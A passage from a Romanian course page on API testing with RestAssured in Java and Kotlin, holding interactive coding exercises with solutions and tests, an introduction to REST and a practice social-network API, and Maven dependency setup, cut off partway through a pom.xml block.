---
title: "Sesiunea 6: Testarea API-urilor REST cu RestAssured în Java & Kotlin"
description: "Testarea API-urilor REST cu RestAssured în Java 21 și Kotlin 2.0: Given/When/Then, JWT, RequestSpecification, Jackson/Kotlinx, JSON Schema, SLA și 4 provocări interactive."
---

<script setup>
// jvm-s6-c1
const jvm_s6_c1_title = "Provocarea 1: Header-ul Authorization Este Corect?"
const jvm_s6_c1_description = "Implementează isValidBearerHeader(header) care returnează true doar dacă header-ul nu este null, începe exact cu \"Bearer \" (B mare, urmat de un spațiu) și după acest prefix urmează un token care nu este gol (spațiile nu se pun la socoteală)."
const jvm_s6_c1_hint = "Verifică întâi null, apoi header.startsWith(\"Bearer \"). Token-ul este header.substring(7); aplică trim() și verifică să nu fie șirul gol (\"\")."
const jvm_s6_c1_initialJava = `public class AuthHeader {
    // true doar pentru "Bearer <token-nevid>"
    public static boolean isValidBearerHeader(String header) {
        // TODO: null, prefixul exact "Bearer " si un token nevid
        return header != null;
    }

    public static void main(String[] args) {
        System.out.println(isValidBearerHeader("Bearer eyJhbGciOiJIUzI1NiJ9.abc.def"));
        System.out.println(isValidBearerHeader("bearer abc"));
    }
}`
const jvm_s6_c1_initialKotlin = `// true doar pentru "Bearer <token-nevid>"
fun isValidBearerHeader(header: String?): Boolean {
    // TODO: null, prefixul exact "Bearer " si un token nevid
    return header != null
}

fun main() {
    println(isValidBearerHeader("Bearer eyJhbGciOiJIUzI1NiJ9.abc.def"))
    println(isValidBearerHeader("bearer abc"))
}`
const jvm_s6_c1_javaSolution = `public class AuthHeader {
    public static boolean isValidBearerHeader(String header) {
        if (header == null || !header.startsWith("Bearer ")) {
            return false;
        }
        String token = header.substring(7).trim();
        return !token.equals("");
    }
}`
const jvm_s6_c1_kotlinSolution = `fun isValidBearerHeader(header: String?): Boolean {
    if (header == null || !header.startsWith("Bearer ")) {
        return false
    }
    val token = header.substring(7).trim()
    return token != ""
}`
const jvm_s6_c1_tests = [
  {
    "name": "Header corect cu token JWT",
    "call": "isValidBearerHeader(\"Bearer eyJhbGciOiJIUzI1NiJ9.abc.def\")",
    "expected": true
  },
  {
    "name": "bearer cu b mic este respins",
    "call": "isValidBearerHeader(\"bearer abc\")",
    "expected": false
  },
  {
    "name": "Fără spațiu după Bearer",
    "call": "isValidBearerHeader(\"Bearerabc\")",
    "expected": false
  },
  {
    "name": "Prefix fără token",
    "call": "isValidBearerHeader(\"Bearer \")",
    "expected": false
  },
  {
    "name": "Token format doar din spații",
    "call": "isValidBearerHeader(\"Bearer    \")",
    "expected": false
  },
  {
    "name": "Basic Auth nu este Bearer",
    "call": "isValidBearerHeader(\"Basic dXNlcjpwYXNz\")",
    "expected": false
  },
  {
    "name": "Header null",
    "call": "isValidBearerHeader(null)",
    "expected": false
  }
]

// jvm-s6-c2
const jvm_s6_c2_title = "Provocarea 2: Extrage un Câmp Text din Răspunsul JSON"
const jvm_s6_c2_description = "Implementează extractJsonString(json, field) pentru un JSON compact (fără spații), ex.: {\"id\":7,\"email\":\"ana@qualiadept.eu\",\"role\":\"admin\"}. Returnează valoarea text a câmpului cerut (fără ghilimele) sau null dacă câmpul text lipsește. Este exact ceea ce face jsonPath().getString(\"email\") în RestAssured, în variantă manuală."
const jvm_s6_c2_hint = "Cheia de căutat este \"\\\"\" + field + \"\\\":\\\"\". Împarte JSON-ul cu split(cheie): dacă rezultatul are mai puțin de 2 bucăți, câmpul lipsește (return null). Altfel valoarea este partea a doua, tăiată la prima ghilimea: parts[1].split(\"\\\"\")[0]. În Java folosește var parts = ..."
const jvm_s6_c2_initialJava = `public class JsonField {
    // {"id":7,"email":"ana@qualiadept.eu"} + "email" -> "ana@qualiadept.eu"; camp lipsa -> null
    public static String extractJsonString(String json, String field) {
        // TODO: construieste cheia "\\"field\\":\\"", foloseste split si verifica lungimea rezultatului
        return null;
    }

    public static void main(String[] args) {
        String body = "{\\"id\\":7,\\"email\\":\\"ana@qualiadept.eu\\",\\"role\\":\\"admin\\"}";
        System.out.println("email = " + extractJsonString(body, "email"));
    }
}`
const jvm_s6_c2_initialKotlin = `// {"id":7,"email":"ana@qualiadept.eu"} + "email" -> "ana@qualiadept.eu"; camp lipsa -> null
fun extractJsonString(json: String, field: String): String? {
    // TODO: construieste cheia "\\"field\\":\\"", foloseste split si verifica parts.size
    return null
}

fun main() {
    val body = "{\\"id\\":7,\\"email\\":\\"ana@qualiadept.eu\\",\\"role\\":\\"admin\\"}"
    val email = extractJsonString(body, "email")
    println("email = $email")
}`
const jvm_s6_c2_javaSolution = `public class JsonField {
    public static String extractJsonString(String json, String field) {
        String key = "\\"" + field + "\\":\\"";
        var parts = json.split(key);
        if (parts.length < 2) {
            return null;
        }
        return parts[1].split("\\"")[0];
    }
}`
const jvm_s6_c2_kotlinSolution = `fun extractJsonString(json: String, field: String): String? {
    val key = "\\"" + field + "\\":\\""
    val parts = json.split(key)
    if (parts.size < 2) {
        return null
    }
    return parts[1].split("\\"")[0]
}`
const jvm_s6_c2_tests = [
  {
    "name": "Extrage email-ul",
    "call": "extractJsonString(\"{\\\"id\\\":7,\\\"email\\\":\\\"ana@qualiadept.eu\\\",\\\"role\\\":\\\"admin\\\"}\", \"email\")",
    "expected": "ana@qualiadept.eu"
  },
  {
    "name": "Extrage ultimul câmp",
    "call": "extractJsonString(\"{\\\"id\\\":7,\\\"email\\\":\\\"ana@qualiadept.eu\\\",\\\"role\\\":\\\"admin\\\"}\", \"role\")",
    "expected": "admin"
  },
  {
    "name": "Câmp lipsă: null",
    "call": "extractJsonString(\"{\\\"id\\\":7,\\\"email\\\":\\\"ana@qualiadept.eu\\\"}\", \"token\")",
    "expected": null
  },
  {
    "name": "Câmp numeric (nu text): null",
    "call": "extractJsonString(\"{\\\"id\\\":7,\\\"email\\\":\\\"ana@qualiadept.eu\\\"}\", \"id\")",
    "expected": null
  },
  {
    "name": "Valoare text goală",
    "call": "extractJsonString(\"{\\\"token\\\":\\\"\\\",\\\"type\\\":\\\"Bearer\\\"}\", \"token\")",
    "expected": ""
  }
]

// jvm-s6-c3
const jvm_s6_c3_title = "Provocarea 3: Toate Răspunsurile Respectă SLA-ul?"
const jvm_s6_c3_description = "Implementează allWithinSla(timesMs, slaMs) care returnează true doar dacă lista NU este goală și fiecare timp de răspuns este mai mic sau egal cu slaMs. O listă goală înseamnă „nu am măsurat nimic”, deci rezultatul este false."
const jvm_s6_c3_hint = "Tratează întâi lista goală (return false). Apoi parcurge timpii: la primul timp mai mare decât slaMs returnează false; dacă bucla se termină, returnează true."
const jvm_s6_c3_initialJava = `import java.util.List;

public class SlaGuard {
    // true doar daca lista nu e goala si toti timpii sunt <= slaMs
    public static boolean allWithinSla(List<Integer> timesMs, int slaMs) {
        for (int t : timesMs) {
            if (t > slaMs) {
                return false;
            }
        }
        // TODO: BUG – pentru o lista goala functia raspunde true
        return true;
    }

    public static void main(String[] args) {
        System.out.println(allWithinSla(List.of(120, 640, 800), 800));
        System.out.println(allWithinSla(List.of(), 800));
    }
}`
const jvm_s6_c3_initialKotlin = `// true doar daca lista nu e goala si toti timpii sunt <= slaMs
fun allWithinSla(timesMs: List<Int>, slaMs: Int): Boolean {
    for (t in timesMs) {
        if (t > slaMs) {
            return false
        }
    }
    // TODO: BUG – pentru o lista goala functia raspunde true
    return true
}

fun main() {
    println(allWithinSla(listOf(120, 640, 800), 800))
    println(allWithinSla(listOf(), 800))
}`
const jvm_s6_c3_javaSolution = `import java.util.List;

public class SlaGuard {
    public static boolean allWithinSla(List<Integer> timesMs, int slaMs) {
        if (timesMs.size() == 0) {
            return false;
        }
        for (int t : timesMs) {
            if (t > slaMs) {
                return false;
            }
        }
        return true;
    }
}`
const jvm_s6_c3_kotlinSolution = `fun allWithinSla(timesMs: List<Int>, slaMs: Int): Boolean {
    if (timesMs.size == 0) {
        return false
    }
    for (t in timesMs) {
        if (t > slaMs) {
            return false
        }
    }
    return true
}`
const jvm_s6_c3_tests = [
  {
    "name": "Toți timpii sub SLA",
    "call": "allWithinSla([120, 640, 800], 800)",
    "expected": true
  },
  {
    "name": "Un singur timp peste SLA strică tot",
    "call": "allWithinSla([120, 801, 300], 800)",
    "expected": false
  },
  {
    "name": "Listă goală: false (nu am măsurat nimic)",
    "call": "allWithinSla([], 800)",
    "expected": false
  },
  {
    "name": "Un singur timp, exact la limită",
    "call": "allWithinSla([800], 800)",
    "expected": true
  },
  {
    "name": "Ultimul timp este cel lent",
    "call": "allWithinSla([10, 20, 3000], 2000)",
    "expected": false
  }
]

// jvm-s6-c4
const jvm_s6_c4_title = "Provocarea 4: Codul de Stare Se Potrivește cu Așteptarea?"
const jvm_s6_c4_description = "Implementează statusMatches(expected, actual). expected este fie un cod exact (\"201\"), fie o familie (\"2xx\", \"4xx\", \"5xx\"). Returnează true dacă actual (int) se potrivește: pentru un cod exact, valorile trebuie să fie identice; pentru o familie, prima cifră a lui actual trebuie să fie egală cu prima cifră din expected."
const jvm_s6_c4_hint = "Transformă actual în text cu \"\" + actual. Dacă expected.endsWith(\"xx\"), compară primele caractere cu substring(0, 1); altfel compară textele întregi (equals în Java, == în Kotlin)."
const jvm_s6_c4_initialJava = `public class StatusExpectation {
    // "201" = cod exact; "2xx" / "4xx" / "5xx" = familie
    public static boolean statusMatches(String expected, int actual) {
        String actualText = "" + actual;
        // TODO: trateaza si familiile de forma "4xx"
        return expected.equals(actualText);
    }

    public static void main(String[] args) {
        System.out.println(statusMatches("201", 201));
        System.out.println(statusMatches("4xx", 404));
    }
}`
const jvm_s6_c4_initialKotlin = `// "201" = cod exact; "2xx" / "4xx" / "5xx" = familie
fun statusMatches(expected: String, actual: Int): Boolean {
    val actualText = "" + actual
    // TODO: trateaza si familiile de forma "4xx"
    return expected == actualText
}

fun main() {
    println(statusMatches("201", 201))
    println(statusMatches("4xx", 404))
}`
const jvm_s6_c4_javaSolution = `public class StatusExpectation {
    public static boolean statusMatches(String expected, int actual) {
        String actualText = "" + actual;
        if (expected.endsWith("xx")) {
            return actualText.substring(0, 1).equals(expected.substring(0, 1));
        }
        return expected.equals(actualText);
    }
}`
const jvm_s6_c4_kotlinSolution = `fun statusMatches(expected: String, actual: Int): Boolean {
    val actualText = "" + actual
    if (expected.endsWith("xx")) {
        return actualText.substring(0, 1) == expected.substring(0, 1)
    }
    return expected == actualText
}`
const jvm_s6_c4_tests = [
  {
    "name": "Cod exact 201",
    "call": "statusMatches(\"201\", 201)",
    "expected": true
  },
  {
    "name": "Cod exact greșit: 200 în loc de 201",
    "call": "statusMatches(\"201\", 200)",
    "expected": false
  },
  {
    "name": "Familia 4xx acceptă 404",
    "call": "statusMatches(\"4xx\", 404)",
    "expected": true
  },
  {
    "name": "Familia 4xx acceptă 422",
    "call": "statusMatches(\"4xx\", 422)",
    "expected": true
  },
  {
    "name": "Familia 2xx respinge 500",
    "call": "statusMatches(\"2xx\", 500)",
    "expected": false
  },
  {
    "name": "Familia 5xx acceptă 503",
    "call": "statusMatches(\"5xx\", 503)",
    "expected": true
  }
]

// jvm-s6-ch1
const jvm_s6_ch1_title = "Mini-Lab Cap. 1: Metode HTTP Idempotente (isIdempotentMethod)"
const jvm_s6_ch1_description = "Returnează true pentru \"GET\", \"PUT\", \"DELETE\", \"HEAD\" (indiferent de majuscule/minuscule), false pentru \"POST\", \"PATCH\" sau altele."
const jvm_s6_ch1_hint = "Normalizează cu .toUpperCase() / .uppercase() și verifică în lista metodelor idempotente."
const jvm_s6_ch1_initialJava = `import java.util.List;

public class HttpMethods {
    public static boolean isIdempotentMethod(String method) {
        // TODO: GET, PUT, DELETE, HEAD -> true
        return false;
    }

    public static void main(String[] args) {
        System.out.println(isIdempotentMethod("GET"));
    }
}`
const jvm_s6_ch1_initialKotlin = `fun isIdempotentMethod(method: String): Boolean {
    // TODO: GET, PUT, DELETE, HEAD -> true
    return false
}

fun main() {
    println(isIdempotentMethod("GET"))
}`
const jvm_s6_ch1_javaSolution = `import java.util.List;

public class HttpMethods {
    public static boolean isIdempotentMethod(String method) {
        return List.of("GET", "PUT", "DELETE", "HEAD").contains(method.toUpperCase());
    }
}`
const jvm_s6_ch1_kotlinSolution = `fun isIdempotentMethod(method: String): Boolean {
    return listOf("GET", "PUT", "DELETE", "HEAD").contains(method.uppercase())
}`
const jvm_s6_ch1_tests = [
  {
    "name": "GET este idempotent",
    "call": "isIdempotentMethod(\"get\")",
    "expected": true
  },
  {
    "name": "POST nu este idempotent",
    "call": "isIdempotentMethod(\"POST\")",
    "expected": false
  },
  {
    "name": "DELETE este idempotent",
    "call": "isIdempotentMethod(\"DELETE\")",
    "expected": true
  }
]

// jvm-s6-ch2
const jvm_s6_ch2_title = "Mini-Lab Cap. 2: Verificare Healthcheck API (isHealthOk)"
const jvm_s6_ch2_description = "Returnează true doar dacă statusCode == 200 ȘI body conține \"UP\" sau \"ok\"."
const jvm_s6_ch2_hint = "Verifică statusCode == 200 && (body.contains(\"UP\") || body.contains(\"ok\"))."
const jvm_s6_ch2_initialJava = `public class HealthCheck {
    public static boolean isHealthOk(int statusCode, String body) {
        // TODO: 200 si body contine UP sau ok
        return false;
    }

    public static void main(String[] args) {
        System.out.println(isHealthOk(200, "{\\"status\\":\\"UP\\"}"));
    }
}`
const jvm_s6_ch2_initialKotlin = `fun isHealthOk(statusCode: Int, body: String): Boolean {
    // TODO: 200 si body contine UP sau ok
    return false
}

fun main() {
    println(isHealthOk(200, "{\\"status\\":\\"UP\\"}"))
}`
const jvm_s6_ch2_javaSolution = `public class HealthCheck {
    public static boolean isHealthOk(int statusCode, String body) {
        return statusCode == 200 && (body.contains("UP") || body.contains("ok"));
    }
}`
const jvm_s6_ch2_kotlinSolution = `fun isHealthOk(statusCode: Int, body: String): Boolean {
    return statusCode == 200 && (body.contains("UP") || body.contains("ok"))
}`
const jvm_s6_ch2_tests = [
  {
    "name": "200 + UP -> true",
    "call": "isHealthOk(200, \"status: UP\")",
    "expected": true
  },
  {
    "name": "503 + UP -> false",
    "call": "isHealthOk(503, \"status: UP\")",
    "expected": false
  },
  {
    "name": "200 + DOWN -> false",
    "call": "isHealthOk(200, \"status: DOWN\")",
    "expected": false
  }
]

// jvm-s6-ch3
const jvm_s6_ch3_title = "Mini-Lab Cap. 3: Constructor Header Bearer JWT (buildBearerHeader)"
const jvm_s6_ch3_description = "Returnează \"Bearer <token>\" dacă token nu este null/gol; altfel returnează \"MISSING_TOKEN\"."
const jvm_s6_ch3_hint = "Verifică token == null || token.trim().equals(\"\")."
const jvm_s6_ch3_initialJava = `public class AuthHeader {
    public static String buildBearerHeader(String token) {
        // TODO: "Bearer " + token sau "MISSING_TOKEN"
        return "MISSING_TOKEN";
    }

    public static void main(String[] args) {
        System.out.println(buildBearerHeader("eyJhbGci"));
    }
}`
const jvm_s6_ch3_initialKotlin = `fun buildBearerHeader(token: String?): String {
    // TODO: "Bearer $token" sau "MISSING_TOKEN"
    return "MISSING_TOKEN"
}

fun main() {
    println(buildBearerHeader("eyJhbGci"))
}`
const jvm_s6_ch3_javaSolution = `public class AuthHeader {
    public static String buildBearerHeader(String token) {
        if (token == null || token.trim().equals("")) return "MISSING_TOKEN";
        return "Bearer " + token.trim();
    }
}`
const jvm_s6_ch3_kotlinSolution = `fun buildBearerHeader(token: String?): String {
    if (token == null || token.trim().equals("")) return "MISSING_TOKEN"
    val clean = token.trim()
    return "Bearer $clean"
}`
const jvm_s6_ch3_tests = [
  {
    "name": "Token valid",
    "call": "buildBearerHeader(\"abc123\")",
    "expected": "Bearer abc123"
  },
  {
    "name": "Null -> MISSING_TOKEN",
    "call": "buildBearerHeader(null)",
    "expected": "MISSING_TOKEN"
  },
  {
    "name": "Gol -> MISSING_TOKEN",
    "call": "buildBearerHeader(\"  \")",
    "expected": "MISSING_TOKEN"
  }
]

// jvm-s6-ch4
const jvm_s6_ch4_title = "Mini-Lab Cap. 4: Rută API Versiune (buildApiRoute)"
const jvm_s6_ch4_description = "Construiește ruta \"<baseUrl>/v<version>/<resource>\" eliminând eventualul '/' de la finalul lui baseUrl."
const jvm_s6_ch4_hint = "Curăță '/' de la finalul lui baseUrl și concatenează \"/v\" + version + \"/\" + resource."
const jvm_s6_ch4_initialJava = `public class ApiRoute {
    public static String buildApiRoute(String baseUrl, int version, String resource) {
        // TODO: "<baseUrl>/v<version>/<resource>"
        return "";
    }

    public static void main(String[] args) {
        System.out.println(buildApiRoute("https://api.hapifyme.com/", 1, "profile"));
    }
}`
const jvm_s6_ch4_initialKotlin = `fun buildApiRoute(baseUrl: String, version: Int, resource: String): String {
    // TODO: "$baseUrl/v$version/$resource"
    return ""
}

fun main() {
    println(buildApiRoute("https://api.hapifyme.com/", 1, "profile"))
}`
const jvm_s6_ch4_javaSolution = `public class ApiRoute {
    public static String buildApiRoute(String baseUrl, int version, String resource) {
        String clean = baseUrl.endsWith("/") ? baseUrl.substring(0, baseUrl.length() - 1) : baseUrl;
        return clean + "/v" + version + "/" + resource;
    }
}`
const jvm_s6_ch4_kotlinSolution = `fun buildApiRoute(baseUrl: String, version: Int, resource: String): String {
    var clean = baseUrl
    if (clean.endsWith("/")) {
        clean = clean.substring(0, clean.length - 1)
    }
    return "$clean/v$version/$resource"
}`
const jvm_s6_ch4_tests = [
  {
    "name": "Cu slash final",
    "call": "buildApiRoute(\"https://api.hapifyme.com/\", 1, \"profile\")",
    "expected": "https://api.hapifyme.com/v1/profile"
  },
  {
    "name": "Fără slash final",
    "call": "buildApiRoute(\"https://api.hapifyme.com\", 2, \"posts\")",
    "expected": "https://api.hapifyme.com/v2/posts"
  }
]

// jvm-s6-ch5
const jvm_s6_ch5_title = "Mini-Lab Cap. 5: Contract Câmpuri JSON (hasRequiredJsonFields)"
const jvm_s6_ch5_description = "Returnează true dacă string-ul JSON conține ambele câmpuri obligatorii (ex: \"id\" și \"email\", căutate cu ghilimele în jur)."
const jvm_s6_ch5_hint = "Verifică json.contains(\"\\\"\" + field1 + \"\\\"\") && json.contains(\"\\\"\" + field2 + \"\\\"\")."
const jvm_s6_ch5_initialJava = `public class JsonContract {
    public static boolean hasRequiredJsonFields(String json, String field1, String field2) {
        // TODO: verifica prezenta ambelor chei JSON
        return false;
    }

    public static void main(String[] args) {
        System.out.println(hasRequiredJsonFields("{\\"id\\":1,\\"email\\":\\"a@b.ro\\"}", "id", "email"));
    }
}`
const jvm_s6_ch5_initialKotlin = `fun hasRequiredJsonFields(json: String, field1: String, field2: String): Boolean {
    // TODO: verifica prezenta ambelor chei JSON
    return false
}

fun main() {
    println(hasRequiredJsonFields("{\\"id\\":1,\\"email\\":\\"a@b.ro\\"}", "id", "email"))
}`
const jvm_s6_ch5_javaSolution = `public class JsonContract {
    public static boolean hasRequiredJsonFields(String json, String field1, String field2) {
        return json.contains("\\"" + field1 + "\\"") && json.contains("\\"" + field2 + "\\"");
    }
}`
const jvm_s6_ch5_kotlinSolution = `fun hasRequiredJsonFields(json: String, field1: String, field2: String): Boolean {
    val k1 = "\\"$field1\\""
    val k2 = "\\"$field2\\""
    return json.contains(k1) && json.contains(k2)
}`
const jvm_s6_ch5_tests = [
  {
    "name": "Ambele câmpuri prezente",
    "call": "hasRequiredJsonFields(\"{\\\"id\\\":1,\\\"email\\\":\\\"a@b.ro\\\"}\", \"id\", \"email\")",
    "expected": true
  },
  {
    "name": "Lipsește email",
    "call": "hasRequiredJsonFields(\"{\\\"id\\\":1}\", \"id\", \"email\")",
    "expected": false
  }
]

// jvm-s6-ch6
const jvm_s6_ch6_title = "Mini-Lab Cap. 6: Evaluare SLA API (evaluateSla)"
const jvm_s6_ch6_description = "Returnează \"FAST\" dacă responseMs <= warnMs, \"SLOW\" dacă responseMs <= failMs, altfel \"SLA_BREACH\"."
const jvm_s6_ch6_hint = "Verifică pragurile crescător cu if / else if."
const jvm_s6_ch6_initialJava = `public class SlaEvaluator {
    public static String evaluateSla(int responseMs, int warnMs, int failMs) {
        // TODO: FAST / SLOW / SLA_BREACH
        return "SLA_BREACH";
    }

    public static void main(String[] args) {
        System.out.println(evaluateSla(180, 200, 500));
    }
}`
const jvm_s6_ch6_initialKotlin = `fun evaluateSla(responseMs: Int, warnMs: Int, failMs: Int): String {
    // TODO: FAST / SLOW / SLA_BREACH
    return "SLA_BREACH"
}

fun main() {
    println(evaluateSla(180, 200, 500))
}`
const jvm_s6_ch6_javaSolution = `public class SlaEvaluator {
    public static String evaluateSla(int responseMs, int warnMs, int failMs) {
        if (responseMs <= warnMs) return "FAST";
        if (responseMs <= failMs) return "SLOW";
        return "SLA_BREACH";
    }
}`
const jvm_s6_ch6_kotlinSolution = `fun evaluateSla(responseMs: Int, warnMs: Int, failMs: Int): String {
    if (responseMs <= warnMs) return "FAST"
    if (responseMs <= failMs) return "SLOW"
    return "SLA_BREACH"
}`
const jvm_s6_ch6_tests = [
  {
    "name": "180ms -> FAST",
    "call": "evaluateSla(180, 200, 500)",
    "expected": "FAST"
  },
  {
    "name": "350ms -> SLOW",
    "call": "evaluateSla(350, 200, 500)",
    "expected": "SLOW"
  },
  {
    "name": "750ms -> SLA_BREACH",
    "call": "evaluateSla(750, 200, 500)",
    "expected": "SLA_BREACH"
  }
]
</script>

# **Sesiunea 6: Testarea API-urilor REST cu RestAssured în Java & Kotlin**

<CourseProgress :total="8" />

<div style="display: flex; gap: 12px; flex-wrap: wrap; margin: 1.5rem 0 0.5rem 0;">
  <a href="/pdfs/sessions/java-kotlin-for-testing/session-6.pdf" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M5 20h14v-2H5v2zm0-10h4V4h6v6h4l-7 7-7-7z"/></svg>Vizualizează suportul de curs (PDF)</a>
  <a href="/downloads/java-kotlin-for-testing/session-6-code-ro.zip" class="download-btn" download><svg viewBox="0 0 24 24"><path d="M5 20h14v-2H5v2zm0-10h4V4h6v6h4l-7 7-7-7z"/></svg>Descarcă codul sursă (ZIP)</a>
</div>


## **Capitolul 1: De ce testăm API-ul direct? 🌐**

**🧠 Perspectivă**

În Sesiunea 5 am învățat să scriem teste care rulează singure, cu JUnit 5 și Kotest. Până acum am testat însă doar cod „din interiorul” proiectului: un calculator de prețuri, o verificare de cod HTTP. Din această sesiune ieșim pe rețea. Testăm o aplicație reală, care rulează pe un server real, prin contractul ei public: API-ul. În Masterclass QA Manual (Sesiunile 8–10) ai trimis cereri cu Postman și le-ai automatizat cu Newman, iar în Python for Testing (Sesiunea 7) ai folosit biblioteca `requests`. Acum facem același lucru pe JVM, cu **REST Assured**, biblioteca standard pentru testarea API-urilor în Java și Kotlin.

### 1.1 Unde stă testul de API în piramidă

O aplicație web modernă are, aproape întotdeauna, două fețe: interfața grafică (ce vede utilizatorul) și API-ul (prin care interfața vorbește cu serverul). Orice regulă de business importantă – „nu poți șterge postarea altcuiva”, „parola trebuie să aibă minimum 5 caractere”, „după ștergere, postarea nu mai există” – este aplicată de server. Interfața doar o afișează.

![Fig. 1 — Unde stă testul de API în piramidă](/images/sessions/java-kotlin-for-testing/jk_s6/fig01_pyramid_api.png)

*Fig. 1 — Unde stă testul de API în piramidă:*

- **Testele unitare (S5)** rulează în milisecunde, dar nu văd niciun server.
- **Testele de API (azi)** verifică regulile de business direct la sursă, fără browser.
- **Testele de UI (S7)** sunt cele mai apropiate de utilizator, dar și cele mai lente și mai fragile.
- **Concluzia:** majoritatea verificărilor de logică se mută la nivel API, iar UI-ul rămâne pentru fluxurile pe care le vede utilizatorul.

Un test de API care creează o postare, o citește, o modifică și o șterge rulează în sub o secundă. Același scenariu prin browser durează de 10–50 de ori mai mult și poate pica din motive care nu țin de regula testată: un element încărcat greu, o animație, un pop-up.

### 1.2 REST pe scurt: resurse, metode, coduri

API-urile pe care le testăm în această sesiune respectă stilul **REST** (Representational State Transfer), descris de Roy Fielding în teza sa de doctorat din anul 2000. Ideea e simplă: serverul expune **resurse** (utilizatori, postări, mesaje), fiecare cu o adresă (URL), iar clientul le manipulează cu un set mic de **metode HTTP**.

![Foto 1 — Roy Fielding, autorul stilului arhitectural REST, la OSCON 2008](/images/sessions/java-kotlin-for-testing/photos/jk_s6_roy_fielding.jpg)

*Foto 1 — Roy Fielding, autorul stilului arhitectural REST, la OSCON 2008. Sursa: Phil Whitehouse, Wikimedia Commons, licență CC BY 2.0*

| Metodă | Ce face | Exemplu în hapifyMe | Cod de succes tipic |
|---|---|---|---|
| `GET` | citește o resursă | `GET /posts/101` | `200 OK` |
| `POST` | creează o resursă | `POST /posts` | `201 Created` |
| `PUT` | înlocuiește o resursă | `PUT /posts/101` | `200 OK` |
| `DELETE` | șterge o resursă | `DELETE /posts/101` | `200 OK` (sau `204`) |

O cerere HTTP are patru părți pe care le vei construi în fiecare test: **metoda și calea**, **header-ele** (de exemplu tipul conținutului și token-ul), **parametrii** (din cale sau din query) și, uneori, **corpul** (un JSON). Răspunsul are, la rândul lui, un **cod de stare**, header-e, un corp și – important pentru noi – un **timp de răspuns**.

![Fig. 2 — Anatomia unei cereri și a unui răspuns HTTP (hapifyMe, real)](/images/sessions/java-kotlin-for-testing/jk_s6/fig02_http_anatomy.png)

*Fig. 2 — Anatomia unei cereri și a unui răspuns HTTP (hapifyMe, real):*

- **În stânga, cererea:** metoda `POST`, calea `/posts`, header-ul `Authorization` cu token-ul și corpul JSON cu textul postării.
- **În dreapta, răspunsul:** codul `201`, header-ul `Content-Type: application/json` și „anvelopa” JSON cu `success`, `status` și `data`.
- **Jos, timpul:** 111 ms, măsurat de noi pe serverul real.
- **Fiecare dintre aceste piese** poate fi verificată de REST Assured într-un singur lanț.

#### 💡 Analogia QualiAdept: „Chelnerul și bucătăria”

Gândește-te la un restaurant. Tu (clientul) nu intri în bucătărie. Îi spui chelnerului ce vrei, într-un format pe care îl înțelege („o pizza, fără ceapă, la masa 4”), iar el îți aduce rezultatul. API-ul este chelnerul: primește o comandă într-un format precis (cererea HTTP) și aduce înapoi farfuria (răspunsul). Un test de API verifică dacă chelnerul aduce exact ce ai comandat, cât de repede și ce face când comanzi ceva ce nu există în meniu.

![Foto 2 — Un chelner la lucru: API-ul este „chelnerul” dintre client și bucătărie](/images/sessions/java-kotlin-for-testing/photos/jk_s6_waiter.jpg)

*Foto 2 — Un chelner la lucru: API-ul este „chelnerul” dintre client și bucătărie. Sursa: Florian Plag, Wikimedia Commons, licență CC BY 2.0*

### 1.3 Aplicația pe care o testăm: hapifyMe API v1

Toată sesiunea lucrăm cu **hapifyMe**, o rețea socială de antrenament a QualiAdept, cu un API REST real: `https://apps.qualiadept.eu/hapifyme/api/v1`. Documentația OpenAPI e la `.../api/v1/docs/index.html`. Toate răspunsurile, codurile și mesajele din această sesiune au fost **observate live** pe 4–5 decembrie 2026, cu conturi de test create special.

![Fig. 3 — hapifyMe API v1: endpoint-urile folosite în sesiune](/images/sessions/java-kotlin-for-testing/jk_s6/fig04_hapifyme_endpoints.png)

*Fig. 3 — hapifyMe API v1: endpoint-urile folosite în sesiune:*

- **Verde:** endpoint-uri publice (`/health`, `/auth/register`, `/auth/login`).
- **Roșu:** endpoint-uri care cer un token `Bearer` (`/auth/me`, `/posts`, `/users/close-account`).
- **Ultima coloană:** codurile de stare pe care le-am văzut efectiv. `503` apare doar în documentație (baza de date indisponibilă).

Iată, de exemplu, răspunsul real la `GET /health`:

```json
{
  "success": true,
  "status": 200,
  "data": {
    "status": "healthy",
    "service": "hapifyMe REST API v1",
    "database": "connected",
    "latency_ms": 0.07,
    "php_version": "8.1.34",
    "timestamp": "2026-12-05T01:21:26+02:00"
  }
}
```

Observă **anvelopa**: orice răspuns hapifyMe are câmpurile `success` și `status`, iar datele utile stau în `data`. În caz de eroare, `data` lipsește și apar `message` (și uneori `errors`). Vom folosi această regularitate în tot restul sesiunii.

> 💡 Știai că? hapifyMe e un mediu de antrenament comun. Fiecare test din această sesiune își creează **propriul utilizator**, cu un e-mail unic (`System.nanoTime()`), și face curățenie la final. Nu folosi niciodată conturile colegilor și nu lăsa date în urmă: un test care murdărește baza de date strică testele altcuiva mâine.

### 1.4 Proiectul Maven al sesiunii

Continuăm în proiectul multi-modul `qualiadept-java-kotlin-for-testing`. Pe lângă JUnit 5 și Kotest din Sesiunea 5, adăugăm REST Assured, validatorul de JSON Schema și Jackson (pentru transformarea JSON ↔ obiecte).

```xml
<!-- pom.xml (părinte) – versiuni noi în <properties> -->
<properties>
    <rest-assured.version>6.3.0</rest-assured.version>
    <jackson.version>2.22.3</jackson.version>
</properties>

<dependencyManagement>
    <dependencies>
        <dependency>
            <groupId>io.rest-assured</groupId>
            <artifactId>rest-assured-bom</artifactId>
            <version>${rest-assured.version}</version>
            <type>pom</type>
            <scope>import</scope>
        </dependency>
    </dependencies>
</dependencyManagement>
```

```xml
<!-- java-tests/pom.xml -->
<dependencies>
    <dependency>
        <groupId>io.rest-assured</groupId>
        <artifactId>rest-assured</artifactId>
        <scope>test</scope>
    </dependency>
    <dependency>
        <groupId>io.rest-assured</groupId>
        <artifactId>json-schema-validator</artifactId>
        <scope>test</scope>
    </dependency>
    <dependency>
        <groupId>com.fasterxml.jackson.core</groupId>
        <artifactId>jackson-databind</artifactId>
        <version>${jackson.version}</version>
        <scope>test</scope>
    </dependency>
</dependencies>
```

```xml
<!-- kotlin-tests/pom.xml – în plus față de Java: extensiile Kotlin și modulul Jackson pentru data classes -->
<dependencies>
    <dependency>
        <groupId>io.rest-assured</groupId>
        <artifactId>kotlin-extensions</artifactId>
        <scope>test</scope>
    </dependency>
    <dependency>
        <groupId>io.rest-assured</groupId>
        <artifactId>json-schema-validator</artifactId>
        <scope>test</scope>
    </dependency>
    <dependency>
        <groupId>com.fasterxml.jackson.module</groupId>
        <artifactId>jackson-module-kotlin</artifactId>
        <version>${jackson.version}</version>
        <scope>test</scope>
    </dependency>
